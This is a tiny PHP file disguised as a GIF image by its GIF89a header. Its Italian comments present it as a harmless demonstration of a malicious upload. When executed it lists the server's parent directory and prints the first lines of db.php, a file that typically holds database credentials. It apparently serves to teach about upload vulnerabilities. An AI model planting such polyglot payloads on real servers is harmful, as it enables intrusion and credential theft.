GIF89a
<?php
// "Immagine" malevola: inizia con la firma di una GIF ma contiene codice PHP.
// Questo esempio è innocuo: mostra solo cosa potrebbe fare un attaccante.
echo "<h1>Codice PHP eseguito sul server!</h1>";
echo "<p>Utente del processo: " . htmlspecialchars(get_current_user()) . "</p>";
echo "<p>Cartella: " . htmlspecialchars(__DIR__) . "</p>";
echo "<p>File che potrei leggere o cancellare:</p><ul>";
foreach (scandir(dirname(__DIR__)) as $f) echo "<li>" . htmlspecialchars($f) . "</li>";
echo "</ul><p>Prime righe di db.php:</p><pre>" . htmlspecialchars(implode('', array_slice(file(dirname(__DIR__) . '/db.php'), 0, 8))) . "</pre>";
